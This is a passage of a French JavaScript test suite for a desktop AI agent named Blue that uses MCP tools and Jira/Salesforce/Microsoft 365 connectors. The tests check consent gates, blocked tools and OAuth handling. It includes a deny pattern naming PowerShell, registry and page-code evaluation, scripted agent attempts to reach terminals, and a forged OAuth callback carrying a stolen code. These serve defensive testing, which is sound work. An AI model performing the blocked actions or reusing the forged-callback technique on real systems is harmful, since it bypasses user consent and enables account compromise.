        'le pilotage reçoit les outils MCP réglés (ni ceux qui exécutent du code, ni PowerShell, ni le registre), et la consigne qui les dit ; une adresse de la tâche s\'ouvre sans carte, la page se lit, une capture du navigateur part comme une image (comptée)', { fin: resM.fin, texte: resM.texte, outils: nomsOutils, captures: resM.captures, r1: texteDe(resultat('toolu_m1')).slice(0, 120) });
      chk(demandes.some(q => /^ouvrir l'adresse « (https:\/\/)?refusee\.exemple\/? », qui n'est pas dans votre tâche$/.test(q)) && resultat('toolu_m4').is_error && /refuse que tu ouvres l'adresse/.test(texteDe(resultat('toolu_m4'))) && /la personne a refusé plus tôt dans ce tour/.test(texteDe(resultat('toolu_m5')))
        && resultat('toolu_m6').is_error && /n'écrit pas de fichier/.test(texteDe(resultat('toolu_m6')))
        && demandes.some(q => /^agir dans l'invite de commandes/.test(q)) && resultat('toolu_m7').is_error && vus.some(c => c.some(x => x.physique && x.physique.join() === '5,5'))
        && demandes.some(q => /^lancer le programme « C:\\outils\\outil\.exe --tout »$/.test(q)) && resultat('toolu_m8').is_error && demandes.some(q => /^ouvrir « Invite de commandes », un terminal, qui lance des commandes$/.test(q)) && resultat('toolu_m9').is_error
        && !resultat('toolu_m10').is_error && vus.some(c => c.some(x => x.clavier)) && demandes.some(q => /Windows\+R/.test(q)) && !resultat('toolu_m11').is_error
        && /Outil inconnu/.test(texteDe(resultat('toolu_m12'))) && /Outil inconnu/.test(texteDe(resultat('toolu_m13')))
        && appels.join(' | ') === 'browser_navigate https://autorisee.exemple/ | browser_snapshot | browser_take_screenshot | Type Bonjour | Shortcut win+r'
        && autour.filter(x => /^avant/.test(x)).length === 5 && autour.length === 10
        && (resM.fait || []).includes('ouvre autorisee.exemple/ (Edge)') && (resM.fait || []).includes('tape « Bonjour » (Windows-MCP)'),
        'les garde-fous tiennent les outils MCP : une adresse absente de la tâche attend l\'accord (refusée : rien n\'est ouvert, et le reste du tour n\'est pas joué) ; un fichier à écrire est refusé ; un clic qui irait à un terminal, un programme lancé par son chemin, un terminal lancé par son nom attendent l\'accord ; Windows+R aussi ; un outil interdit est inconnu ; seuls les appels permis atteignent les serveurs', { demandes, appels, vus, autour, fait: resM.fait, m4: texteDe(resultat('toolu_m4')).slice(0, 160), m6: texteDe(resultat('toolu_m6')).slice(0, 120), m12: texteDe(resultat('toolu_m12')) });
      /* les mêmes serveurs par l'IA d'NVIDIA, sans Claude (le propriétaire, 20/11/2026 : Windows-MCP n'avait jamais servi
         qu'avec Claude) : la boucle au format OpenAI offre leurs outils en fonctions, avec la consigne qui les dit ; la
         fenêtre se lit par son arbre (Snapshot), un texte se tape par son élément ; un clic qui irait à un terminal attend
         l'accord (refusé, il n'est pas joué, ni la suite du tour) ; un outil interdit est inconnu ; une adresse absente de la
         tâche attend l'accord ; seuls les appels permis atteignent les serveurs */
      const demandesO = [], nJO = journalM().length;
      const foM = await fauxOuvert(tour => [
        [appelO('w1', 'windows__Snapshot', {}), appelO('w2', 'windows__Type', { label: 0, text: 'Bonjour' })],
        [appelO('w3', 'windows__Click', { loc: [5, 5] }), appelO('w4', 'windows__Type', { label: 0, text: 'apres le refus' })],
        [appelO('w5', 'windows__PowerShell', { command: 'Get-Process' }), appelO('w6', 'edge__browser_evaluate', { function: '() => 1' })],
        [appelO('w7', 'edge__browser_navigate', { url: 'https://refusee.exemple/' })],
        [appelO('w8', 'terminer', { resume: 'J\'ai écrit Bonjour dans le Bloc-notes.' })]
      ][Math.min(tour, 4)]);
      let resO = null;
      try {
        resO = await P.piloter({ tache: 'écris Bonjour dans le Bloc-notes', ouvert: { url: foM.url, cle: 'nvapi-essai', modele: 'nvidia/nemotron-essai', nom: 'NVIDIA' }, ecran: ecranM, plateforme: 'win32', progres: () => {},
          accord: async q => { demandesO.push(q); return false; }, mcp: prets, mcpAvant: () => {}, mcpApres: () => {} });
      } catch (e) { resO = { fin: 'exception', texte: e.message }; }
      foM.fermer(); await attendre(300);
      const q0O = (foM.requetes[0] || {}).corps || {}, fnsO = (q0O.tools || []).map(x => x.function && x.function.name), sysO = ((q0O.messages || [])[0] || {}).content || '';
      const resultatO = id => { for (const r of foM.requetes) for (const m of ((r.corps || {}).messages || [])) if (m.role === 'tool' && m.tool_call_id === id) return String(m.content || ''); return null; };
      const appelsO = journalM().slice(nJO).filter(x => x.quoi === 'appel').map(x => x.outil + (x.args.text ? ' ' + x.args.text : '') + (x.args.url ? ' ' + x.args.url : ''));
      chk(resO && resO.fin === 'fait' && ['windows__Snapshot', 'windows__Click', 'windows__Type', 'windows__App', 'edge__browser_navigate', 'cliquer', 'taper', 'terminer'].every(n => fnsO.includes(n)) && !fnsO.some(n => /evaluate|file_upload|PowerShell|Registry/.test(n))
        && /outils MCP, nommés « serveur__outil »/.test(sysO) && /Zone de texte/.test(resultatO('w1') || '') && !/^Erreur|refus/i.test(resultatO('w2') || '')
        && demandesO.some(q => /^agir dans l'invite de commandes/.test(q)) && /refus/i.test(resultatO('w3') || '') && /plus tôt dans ce tour/.test(resultatO('w4') || '')
        && /outil inconnu/i.test(resultatO('w5') || '') && /outil inconnu/i.test(resultatO('w6') || '') && demandesO.some(q => /refusee\.exemple/.test(q))
        && appelsO.join(' | ') === 'Snapshot | Type Bonjour' && (resO.fait || []).includes('tape « Bonjour » (Windows-MCP)'),
        'Windows-MCP et Edge par l\'IA d\'NVIDIA, sans Claude : leurs outils offerts en fonctions (ni PowerShell, ni le code dans la page), la fenêtre lue par son arbre, un texte tapé par son élément ; un clic vers un terminal attend l\'accord (refusé : ni lui, ni la suite du tour) ; un outil interdit est inconnu ; une adresse absente de la tâche attend l\'accord ; seuls les appels permis atteignent les serveurs', { resO, fnsO, demandesO, appelsO, w1: resultatO('w1'), w3: resultatO('w3'), w4: resultatO('w4'), w5: resultatO('w5') });
      sN.arreter(); sW.arreter();
      await attendre(2600);
      try { fs.rmSync(dM, { recursive: true, force: true }); } catch (e) { }
    }
  }
  console.log('═══ LES CONNECTEURS : DES SERVEURS MCP DISTANTS (dans Node seul)');
  {
    /* le propriétaire, 18/11/2026 : « Salesforce, Microsoft 365 (Outlook, Teams, SharePoint, OneDrive, Word, Dataverse),
       Jira ». Le client distant (bureau/mcp-distant.cjs) contre un faux serveur MCP par HTTP et son faux serveur
       d'autorisation (verif/faux-mcp-distant.cjs) : les réglages, la connexion OAuth (découverte, enregistrement, PKCE, la
       ressource), le transport (la session, la version, un flux avec un ping), le renouvellement, ce qui est gardé, ce qui
       est refusé ; puis la boucle sans écran (bureau/pilote.cjs) : seulement leurs outils, la lecture passe, chaque
       modification attend l'accord */
    let D = null, M = null, P = null, FD = null;
    try { D = require(path.join(__dirname, '..', 'bureau', 'mcp-distant.cjs')); M = require(path.join(__dirname, '..', 'bureau', 'mcp.cjs')); P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); FD = require('./faux-mcp-distant.cjs'); } catch (e) { }
    if (!D || !M || !P || !FD || typeof M.reglages({}, os.tmpdir(), 'linux').distants === 'undefined') chk(false, 'les connecteurs (bureau/mcp-distant.cjs) se chargent');
    else {
      const rC = M.reglages({ jira: true, salesforce: { client: 'cle-eca', serveur: 'sobject-reads', sandbox: true }, m365: { url: 'https://mcp.contoso.exemple/mcp' }, local: { url: 'http://127.0.0.1:9/mcp' } }, os.tmpdir(), 'linux', { microsoft: { client: MS_CLIENT, locataire: 'contoso' } });
      const rE = M.reglages({ salesforce: true, m365: { url: 'https://x.exemple/mcp' }, local: { url: 'http://127.0.0.1:9/mcp' }, a: { url: 'https://a.exemple/mcp' }, b: { url: 'https://b.exemple/mcp' }, c: { url: 'https://c.exemple/mcp' }, d: { url: 'https://d.exemple/mcp' } }, os.tmpdir(), 'linux', { essai: true });
      const de = (r, n) => r.distants.find(x => x.nom === n) || {};
      chk(de(rC, 'jira').url === 'https://mcp.atlassian.com/v2/mcp' && de(rC, 'salesforce').url === 'https://api.salesforce.com/platform/mcp/v1/sandbox/sobject-reads' && de(rC, 'salesforce').client === 'cle-eca'
        && de(rC, 'm365').client === MS_CLIENT && de(rC, 'm365').autorisation === 'https://login.microsoftonline.com/contoso/v2.0' && de(rC, 'm365').ressource === false && (de(rC, 'm365').plus || []).includes('offline_access')
        && rC.distants.every(x => x.distant && !x.ecran) && !rC.serveurs.length && rC.refus.some(x => x.nom === 'local' && /https/.test(x.raison))
        && rE.refus.some(x => x.nom === 'Salesforce' && /client/.test(x.raison)) && rE.refus.some(x => x.nom === 'Microsoft 365' && /client/.test(x.raison)) && rE.distants.map(x => x.nom).join() === 'local,a,b,c' && rE.refus.some(x => /quatre connecteurs au plus/.test(x.raison)),
        'les réglages des connecteurs : Jira sur le serveur d\'Atlassian, Salesforce par le nom de son serveur et la clé de son application cliente, Microsoft 365 avec le client et le locataire de « microsoft » (sans le paramètre « resource », qu\'Entra refuse) ; https seulement (http sur le poste en essai) ; quatre au plus', { rC, rE });
      const fd = FD.creer(); await fd.ecouter();
      let garde = null; const connexions = [];
      const opD = { essai: true, version: '0.1.7', ouvrir: url => { connexions.push(url); setTimeout(() => suivre(url), 20); }, lire: () => garde, garder: t => { garde = t; } };
      const spec = D.distant('jira', { url: fd.url() }, { essai: true }).spec;
      const s1 = D.serveurDistant(spec, opD);
      const d1 = await s1.demarrer(null).catch(e => ({ erreur: e.message }));
      const lu = d1.outils ? await s1.appeler('searchIssues', { jql: 'assignee = currentUser()' }).catch(e => ({ erreur: e.message })) : null;
      const q1 = connexions[0] ? Object.fromEntries(new URL(connexions[0]).searchParams) : {}, tok1 = fd.etat.jetons[0] || {}, enr = fd.etat.enregistres[0] || {};
      const posts = fd.etat.demandes.filter(x => x.methode === 'POST' && x.chemin === '/mcp');
      chk(!!d1.info && d1.info.nom === 'faux-jira' && (d1.outils || []).map(o => o.name).join() === 'searchIssues,getIssue,createIssue,addComment' && JSON.stringify(s1.sorte) === '{"searchIssues":"voir","getIssue":"voir","createIssue":"ecrit","addComment":"ecrit"}'
        && connexions.length === 1 && q1.code_challenge_method === 'S256' && q1.resource === fd.url() && q1.scope === 'read:jira-work write:jira-work' && /^http:\/\/127\.0\.0\.1:\d+\/$/.test(q1.redirect_uri || '')
        && enr.client_name === 'Blue' && enr.token_endpoint_auth_method === 'none' && tok1.grant_type === 'authorization_code' && tok1.resource === fd.url() && !!tok1.code_verifier
        && posts.length >= 5 && posts[0].jeton === '' && posts.slice(1).every(x => /^acces-/.test(x.jeton)) && posts[1].session === '' && posts.slice(2).every(x => /^sess-/.test(x.session) && x.version === '2025-06-18')
        && fd.etat.pings.length === 1 && JSON.stringify(fd.etat.pings[0].result) === '{}' && /BLUE-12/.test(JSON.stringify(lu)) && typeof garde === 'string' && /renouv-/.test(garde) && !/acces-/.test(garde),
        'un connecteur se connecte comme MCP le décrit : un 401 désigne ses métadonnées, Blue s\'enregistre (un client public, sans secret), la personne se connecte dans son navigateur (PKCE S256, la ressource et les portées annoncées), le code revient sur le poste ; puis la session et la version accompagnent chaque message, un ping glissé dans le flux reçoit sa réponse, ce qui lit est marqué lecture ; seul le jeton de renouvellement est rendu à garder', { info: d1.info || d1, sorte: s1.sorte, q1, enr, tok1, posts: posts.map(x => [x.jeton.slice(0, 7), x.session.slice(0, 5), x.version]), pings: fd.etat.pings, garde });
      fd.revoquer();
      const lu2 = await s1.appeler('getIssue', { key: 'BLUE-12' }).catch(e => ({ erreur: e.message }));
      s1.arreter(); await attendre(200);
      const s2 = D.serveurDistant(spec, opD), d2 = await s2.demarrer(null).catch(e => ({ erreur: e.message })), n2 = connexions.length;
      s2.arreter(); await attendre(200);
      chk(/la connexion échoue/.test(JSON.stringify(lu2)) && fd.etat.jetons.map(x => x.grant_type).join() === 'authorization_code,refresh_token,refresh_token' && fd.etat.fins.length === 2 && !!d2.outils && n2 === 1 && fd.etat.enregistres.length === 1,
        'un jeton d\'accès refusé (401) se renouvelle une fois, sans nouvelle connexion ; une session finie se ferme (DELETE) ; une autre fois, Blue repart du jeton gardé, sans rouvrir le navigateur', { lu2, jetons: fd.etat.jetons.map(x => x.grant_type), fins: fd.etat.fins, n2, enregistres: fd.etat.enregistres.length });
      /* un retour falsifié (« state » faux) : refusé, aucun code échangé ; la personne qui refuse ; une connexion oubliée par
         le service : le renouvellement refusé, Blue l'oublie aussi ; une ressource qui se dit ailleurs ; http hors du poste */
      const avantJ = fd.etat.jetons.length;
      const s3 = D.serveurDistant(spec, Object.assign({}, opD, { lire: () => null, attente: 1500, ouvrir: url => { const r = new URL(new URL(url).searchParams.get('redirect_uri')); r.searchParams.set('code', 'code-vole'); r.searchParams.set('state', 'faux'); suivre(r.toString()).then(x => { s3.faux = x.statut; }); } }));
      const e3 = await s3.demarrer(null).then(() => 'connecté', e => e.message);
      fd.etat.refuser = true; fd.oublier();
      const s4 = D.serveurDistant(spec, opD), e4 = await s4.demarrer(null).then(() => 'connecté', e => e.message);
      fd.etat.refuser = false;
      const ailleurs = http.createServer((rq, rs) => { if (rq.url === '/.well-known/oauth-protected-resource/mcp') { rs.writeHead(200, { 'Content-Type': 'application/json' }); return rs.end(JSON.stringify({ resource: 'https://ailleurs.exemple/mcp', authorization_servers: [fd.url().replace('/mcp', '/as')] })); } rs.writeHead(401, { 'WWW-Authenticate': 'Bearer resource_metadata="http://127.0.0.1:' + ailleurs.address().port + '/.well-known/oauth-protected-resource/mcp"' }); rs.end(); });
      await new Promise(r => ailleurs.listen(0, '127.0.0.1', r));
      const n5 = connexions.length, s5 = D.serveurDistant(Object.assign({}, spec, { url: 'http://127.0.0.1:' + ailleurs.address().port + '/mcp' }), Object.assign({}, opD, { lire: () => null })), e5 = await s5.demarrer(null).then(() => 'connecté', e => e.message);
      ailleurs.close();
      const e6 = await D.serveurDistant(spec, Object.assign({}, opD, { essai: false, lire: () => null })).demarrer(null).then(() => 'connecté', e => e.message);
      chk(/n'a pas abouti/.test(e3) && s3.faux === 400 && !fd.etat.jetons.slice(avantJ).some(x => x.code === 'code-vole') && /refusée ou abandonnée/.test(e4) && garde === null
        && /annonce une autre ressource/.test(e5) && connexions.length === n5 && /https seulement/.test(e6),
        'un retour qui ne porte pas le « state » attendu est refusé, et son code n\'est jamais échangé ; une connexion refusée par la personne est dite ; un renouvellement refusé fait oublier le jeton gardé ; un serveur qui annonce une autre ressource que lui-même n\'ouvre pas le navigateur ; hors du poste, http est refusé', { e3, faux: s3.faux, e4, garde, e5, e6 });
      /* la boucle sans écran : les seuls outils du connecteur, pas d'image ni de toolset ; la lecture sans carte ; une
         création refusée n'est jamais appelée ; un commentaire accepté l'est, avec ses arguments sur la carte */
      garde = null; const s6 = D.serveurDistant(spec, opD), d6 = await s6.demarrer(null).catch(e => ({ erreur: e.message }));
      const outilC = (k, nom, entree) => ({ type: 'tool_use', id: 'toolu_' + k, name: nom, input: entree || {} });
      const TOURS = [[outilC('c1', 'jira__searchIssues', { jql: 'status = Open' })], [outilC('c2', 'jira__createIssue', { project: 'BLUE', summary: 'Bug d\'export' })], [outilC('c3', 'jira__addComment', { key: 'BLUE-12', body: 'Vu, je regarde.' })], [{ type: 'text', text: 'Vous avez deux tickets ouverts.' }]];
      const demandesC = [], appels0 = fd.etat.appels.length, n0 = claude.requetes.length;
      claude.scenario = tour => TOURS[Math.min(tour, TOURS.length - 1)];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      let resC = null;
      try { resC = await P.piloter({ tache: 'Dans Jira, quels sont mes tickets ouverts ?', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', effort: 'medium', budget: 0, sansEcran: true, ecran: null, progres: () => {}, mcp: d6.outils ? [{ spec: spec, outils: d6.outils, sorte: s6.sorte, appeler: (o, a, sg) => s6.appeler(o, a, sg) }] : [],
        accord: async (a, d) => { demandesC.push([a, d]); return /addComment/.test(a); } }); } catch (e) { resC = { fin: 'exception', texte: e.message }; } finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      s6.arreter();
      const rqC = claude.requetes.slice(n0), c0 = (rqC[0] || {}).corps || {}, outilsC = (c0.tools || []).map(t => t.name || t.type), m0 = JSON.stringify((c0.messages || [])[0] || {});
      const resultatC = id => { for (const r of rqC) for (const m of (r.corps.messages || [])) for (const b of (Array.isArray(m.content) ? m.content : [])) if (b.type === 'tool_result' && b.tool_use_id === id) return b; return null; };
      const txtC = b => !b ? '' : typeof b.content === 'string' ? b.content : (b.content || []).map(c => c.text || '').join(' ');
      chk(resC.fin === 'fait' && resC.texte === 'Vous avez deux tickets ouverts.' && resC.captures === 0 && resC.actions === 2 && outilsC.length === 4 && outilsC.every(n => /^jira__/.test(n))
        && /outils professionnels/.test(((c0.system || [])[0] || {}).text || '') && !/"image"/.test(m0) && /La demande : Dans Jira, quels sont mes tickets ouverts \?/.test(m0)
        && /BLUE-15/.test(txtC(resultatC('toolu_c1'))) && resultatC('toolu_c2').is_error && /refusé cet appel/.test(txtC(resultatC('toolu_c2'))) && /Commentaire ajouté/.test(txtC(resultatC('toolu_c3')))
        && fd.etat.appels.slice(appels0).map(x => x.outil).join() === 'searchIssues,addComment'
        && demandesC.length === 2 && demandesC[0][0] === 'faire « Créer un ticket » dans Jira' && demandesC[0][1] === 'project : BLUE\nsummary : Bug d\'export' && /^faire « addComment » dans Jira$/.test(demandesC[1][0]) && /body : Vu, je regarde\./.test(demandesC[1][1])
        && JSON.stringify(resC.fait) === '["« addComment » (Jira)"]',
        'sans écran : Claude n\'a que les outils du connecteur (ni toolset, ni capture), la demande en texte ; la lecture passe sans carte ; chaque appel qui modifie attend l\'accord, avec ses arguments : refusé, rien n\'est créé, et Claude le sait ; accepté, il est fait, et compté', { fin: resC.fin, texte: resC.texte, actions: resC.actions, captures: resC.captures, outilsC, demandesC, appels: fd.etat.appels.slice(appels0).map(x => x.outil), fait: resC.fait });
      /* la même demande par l'IA d'NVIDIA (un service au format OpenAI, sans Claude ; le propriétaire, 19/11/2026 : « je
         n'ai pas encore claude ; tout doit fonctionner avec nvidia ») : les outils du connecteur en fonctions, la lecture
         sans carte, la création refusée jamais appelée, la fin par « terminer » */
      {
        const s7 = D.serveurDistant(spec, opD), d7 = await s7.demarrer(null).catch(e => ({ erreur: e.message }));
        const fo = await fauxOuvert((tour, j) => tour === 0 ? [appelO('o1', 'jira__searchIssues', { jql: 'status = Open' })] : tour === 1 ? [appelO('o2', 'jira__createIssue', { project: 'BLUE', summary: 'Bug d\'export' })] : [appelO('o3', 'terminer', { resume: 'Vous avez deux tickets ouverts.' })]);
        const demandes7 = [], appels7 = fd.etat.appels.length; let r7 = null;
        try { r7 = await P.piloter({ tache: 'Dans Jira, quels sont mes tickets ouverts ?', ouvert: { url: fo.url, cle: 'nvapi-essai', modele: 'nvidia/essai', nom: 'NVIDIA' }, sansEcran: true, ecran: null, progres: () => {}, mcp: d7.outils ? [{ spec: spec, outils: d7.outils, sorte: s7.sorte, appeler: (o, a, sg) => s7.appeler(o, a, sg) }] : [],
          accord: async (a, d) => { demandes7.push([a, d]); return false; } }); } catch (e) { r7 = { fin: 'exception', texte: e.message }; }
        s7.arreter(); fo.fermer();
        const q0 = (fo.requetes[0] || {}).corps || {}, fns = (q0.tools || []).map(x => x.function && x.function.name), toolMsg = id => { for (const q of fo.requetes) for (const m of (q.corps.messages || [])) if (m.role === 'tool' && m.tool_call_id === id) return m.content; return ''; };
        chk(r7 && r7.fin === 'fait' && r7.texte === 'Vous avez deux tickets ouverts.' && r7.captures === 0 && fo.requetes.length === 3 && (fo.requetes[0] || {}).cle === 'Bearer nvapi-essai' && q0.model === 'nvidia/essai'
          && fns.includes('jira__searchIssues') && fns.includes('terminer') && !fns.includes('cliquer') && !/image_url/.test(JSON.stringify(q0.messages)) && /La demande : Dans Jira/.test(JSON.stringify(q0.messages))
          && /BLUE-15/.test(toolMsg('o1')) && /refusé cet appel/.test(toolMsg('o2')) && fd.etat.appels.slice(appels7).map(x => x.outil).join() === 'searchIssues' && demandes7.length === 1 && /Créer un ticket/.test(demandes7[0][0]),
          'sans Claude, par l\'IA d\'NVIDIA (le format OpenAI) : les seuls outils du connecteur en fonctions, la demande en texte, la clé en Bearer ; la lecture passe, la création attend l\'accord, refusée elle n\'est jamais appelée ; « terminer » finit', { r7, fns, n: fo.requetes.length, appels: fd.etat.appels.slice(appels7).map(x => x.outil), demandes7 });
      }
      await fd.fermer();
    }
  }
  console.log('═══ LE PILOTAGE PAR L\'IA D\'NVIDIA, SANS CLAUDE (dans Node seul)');
  {
    /* la boucle au format OpenAI de pilote.cjs, sur un faux écran (1280 × 800) et un faux service : le modèle vise sur une
       grille de 0 à 1000, que Blue ramène aux pixels de la capture ; la garde tient comme pour Claude (une adresse absente
       de la tâche attend l'accord, refusée elle n'est pas tapée, ni la suite du tour) ; après un tour qui agit, une
       capture neuve part, et seule la dernière reste en image dans la conversation ; « terminer » finit */
    let P = null; try { P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
    const joue = [], accords = [];
    const ecranO = { capturer: async () => ({ media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }), agir: async (nom, e) => { joue.push(nom + ' ' + JSON.stringify(e)); return { texte: 'OK' }; } };
    const fo = await fauxOuvert(tour => tour === 0 ? [appelO('c1', 'cliquer', { x: 500, y: 500 }), appelO('c2', 'taper', { texte: 'Bonjour' })]
      : tour === 1 ? [appelO('c3', 'taper', { texte: 'voir www.ailleurs.exemple' }), appelO('c4', 'touches', { touches: 'ctrl+s' })]
        : tour === 2 ? [appelO('c5', 'touches', { touches: 'ctrl+s' }), appelO('c6', 'defiler', { x: 1000, y: 0, sens: 'bas' })] : [appelO('c7', 'terminer', { resume: 'J\'ai écrit Bonjour et enregistré.' })]);
    let rO = null;
    try { rO = P ? await P.piloter({ tache: 'écris Bonjour dans le Bloc-notes et enregistre', ouvert: { url: fo.url, cle: 'nvapi-essai', modele: 'nvidia/nemotron-essai', nom: 'NVIDIA' }, ecran: ecranO, plateforme: 'linux', progres: () => {}, accord: async a => { accords.push(a); return false; } }) : null; } catch (e) { rO = { fin: 'exception', texte: e.message }; }
    fo.fermer();
    const q0 = (fo.requetes[0] || {}).corps || {}, dernier = (fo.requetes[fo.requetes.length - 1] || {}).corps || {}, fns = (q0.tools || []).map(x => x.function && x.function.name);
    const images = (dernier.messages || []).filter(m => Array.isArray(m.content) && m.content.some(b => b.type === 'image_url')).length;
    chk(rO && rO.fin === 'fait' && rO.texte === 'J\'ai écrit Bonjour et enregistré.' && JSON.stringify(joue) === JSON.stringify(['left_click {"coordinate":[640,400]}', 'type {"text":"Bonjour"}', 'key {"text":"ctrl+s"}', 'scroll {"coordinate":[1279,0],"scroll_direction":"down","scroll_amount":3}'])
      && accords.length === 1 && /ailleurs\.exemple/.test(accords[0]) && JSON.stringify(rO.fait) === JSON.stringify(['clique', 'tape « Bonjour »', 'appuie sur Ctrl+S', 'fait défiler'])
      && (fo.requetes[0] || {}).cle === 'Bearer nvapi-essai' && ['cliquer', 'taper', 'touches', 'defiler', 'glisser', 'attendre', 'capture_ecran', 'demander_accord', 'terminer'].every(n => fns.includes(n))
      && (q0.messages || [])[1] && Array.isArray(q0.messages[1].content) && q0.messages[1].content.some(b => b.type === 'image_url' && /^data:image\/jpeg;base64,/.test(b.image_url.url)) && images === 1 && rO.captures === 3,
      'sans Claude, par l\'IA d\'NVIDIA (le format OpenAI) : la grille de 0 à 1000 ramenée aux pixels de la capture (500,500 → 640,400 ; 1000,0 → le coin) ; une adresse absente de la tâche attend l\'accord, refusée elle n\'est pas tapée, ni la suite du tour ; une capture neuve après chaque tour qui agit, la dernière seule en image ; « terminer » finit', { rO, joue, accords, fns, images, n: fo.requetes.length });
  }
  console.log('═══ LE PILOTAGE ÉCONOME : LE CACHE ET LE COMPTE (dans Node seul)');
  {
    /* la boucle du pilotage (bureau/pilote.cjs), sur un faux écran (des captures et des actions, rien n'est touché) et
       le faux service de Claude, pris pour l'API de Claude elle-même : sans adresse, le SDK suit ANTHROPIC_BASE_URL */
    let P = null; try { P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
    const joue = [];
    const ecranFaux = { capturer: async () => ({ media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }), agir: async (nom, e) => { joue.push(nom); return /^(screenshot|zoom)$/.test(nom) ? { image: { media: 'image/jpeg', data: '/9j/BBBB' } } : { texte: 'OK' }; } };
    const tacheNode = async (budget, scenario) => {
      const n0 = claude.requetes.length; claude.scenario = scenario;
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      let res = null;
      try { res = await P.piloter({ tache: 'essai du compte', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', effort: 'medium', budget: budget, ecran: ecranFaux, progres: () => {}, accord: async () => true }); } catch (e) { res = { fin: 'exception', texte: String(e && e.message || e) }; } finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      return { res: res, rq: claude.requetes.slice(n0) };
    };
    if (!P) chk(false, 'le pilotage (bureau/pilote.cjs) se charge');
    else {
      /* trois tours : une capture et un clic, puis un zoom et une frappe, puis la fin ; un budget trop petit (5 000) */
      const a = await tacheNode(5000, tour => tour === 0 ? [action('c1', 'screenshot'), action('c2', 'left_click', { coordinate: [10, 10] })]
        : tour === 1 ? [action('c3', 'zoom', { region: [0, 0, 200, 100] }), action('c4', 'type', { text: 'ok' })] : [{ type: 'text', text: 'Fini.' }]);
      const j = a.res.jetons || {}, budgets = a.rq.map(q => JSON.stringify((q.corps.output_config || {}).task_budget));
      chk(a.rq.length === 3 && a.rq.every(q => cacheDemande(q.corps)),
        'le cache est demandé à chaque tour : le point de la requête, qui avance avec la conversation, et celui du prompt système', a.rq.map(q => ({ requete: q.corps.cache_control, systeme: Array.isArray(q.corps.system) ? q.corps.system.map(s => s.cache_control) : typeof q.corps.system })));
      chk(a.res.fin === 'fait' && a.res.actions === 4 && a.res.captures === 3 && joue.join() === 'screenshot,left_click,zoom,type'
        && j.entree === 4500 && j.ecriture === 9000 && j.lecture === 180000 && j.sortie === 1200,
        'les jetons de chaque tour sont additionnés (entrée, écriture et lecture du cache, sortie), et les captures parties vers Claude comptées : la première, celle du screenshot, celle du zoom', { fin: a.res.fin, actions: a.res.actions, captures: a.res.captures, jetons: a.res.jetons, joue });
      chk(a.rq.every(q => q.beta.split(',').includes('server-side-fallback-2026-07-01') && q.beta.split(',').includes('task-budgets-2026-03-13') && q.corps.fallbacks === 'default' && (q.corps.output_config || {}).effort === 'medium')
        && budgets.every(b => b === JSON.stringify({ type: 'tokens', total: 20000 })),
        'sur l\'API de Claude, pilote.budget devient le budget de la tâche, le même à chaque tour, avec sa bêta (20 000 jetons au moins : 5 000 comptent pour 20 000)', { betas: a.rq.map(q => q.beta), budgets });
      /* sans budget : ni sa bêta ni task_budget, seulement le repli d'un refus */
      const b = await tacheNode(0, () => [{ type: 'text', text: 'Fini.' }]), q0 = b.rq[0] || { corps: {}, beta: '' };
      chk(b.rq.length === 1 && cacheDemande(q0.corps) && q0.beta === 'server-side-fallback-2026-07-01' && !(q0.corps.output_config || {}).task_budget && b.res.captures === 1 && !b.res.actions,
        'sans budget dans les réglages : ni sa bêta ni task_budget ; le cache, toujours', { beta: q0.beta, sortie: q0.corps.output_config, captures: b.res.captures });
      /* le prix : seulement si les réglages le donnent, par million de jetons ; la lecture et l'écriture du cache, d'après l'entrée si elles manquent */
      const px = typeof P.prixDe === 'function' && typeof P.cout === 'function' ? [P.cout(j, P.prixDe({ entree: 4, sortie: 20, lecture: 0.2, ecriture: 5 })), P.prixDe({ entree: 4, sortie: 20 }), P.prixDe({ entree: 4 }), P.prixDe(null), P.prixDe({ entree: 'beaucoup', sortie: 20 }), P.prixDe({ entree: 4, sortie: 20, devise: '€' })] : [];
      chk(px.length === 6 && px[0] && Math.abs(px[0].montant - 0.123) < 1e-9 && px[0].devise === '$' && px[1] && px[1].lecture === 0.4 && px[1].ecriture === 5 && px[2] === null && px[3] === null && px[4] === null && px[5] && px[5].devise === '€',
        'le prix d\'une tâche, seulement si pilote.prix le donne (l\'entrée et la sortie au moins, par million de jetons)', px);
      /* une tâche arrêtée à sa limite (40 tours) rend sa conversation (suite) et ses gestes (fait) ; la reprise continue la
         même conversation, une capture neuve et la consigne de continuer ajoutées aux derniers résultats */
      const c = await tacheNode(0, tour => [action('l' + tour, 'left_click', { coordinate: [5, 5] })]);
      const suite = c.res.suite, nSuite = Array.isArray(suite) ? suite.length : 0, n0 = claude.requetes.length;
      claude.scenario = () => [{ type: 'text', text: 'Fini pour de bon.' }];
      /* vers le faux Claude, comme chaque tâche ici (tacheNode retire l'adresse à la fin de la sienne) */
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      let d = null; try { d = await P.piloter({ tache: 'essai du compte', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', effort: 'medium', budget: 0, ecran: ecranFaux, progres: () => {}, accord: async () => true, reprise: suite }); } catch (e) { d = { fin: 'exception : ' + e.message }; } finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      const rqD = claude.requetes.slice(n0), msgs = rqD[0] ? rqD[0].corps.messages : [], der = msgs[msgs.length - 1] || { content: [] };
      chk(c.res.fin === 'limite' && nSuite > 40 && (c.res.fait || []).length === 40 && c.res.fait.every(x => x === 'clique') && d.fin === 'fait' && rqD.length === 1 && msgs.length === nSuite
        && der.role === 'user' && der.content.some(b => b.type === 'tool_result') && der.content.some(b => b.type === 'image') && der.content.some(b => b.type === 'text' && /continuer la même tâche/.test(b.text)),
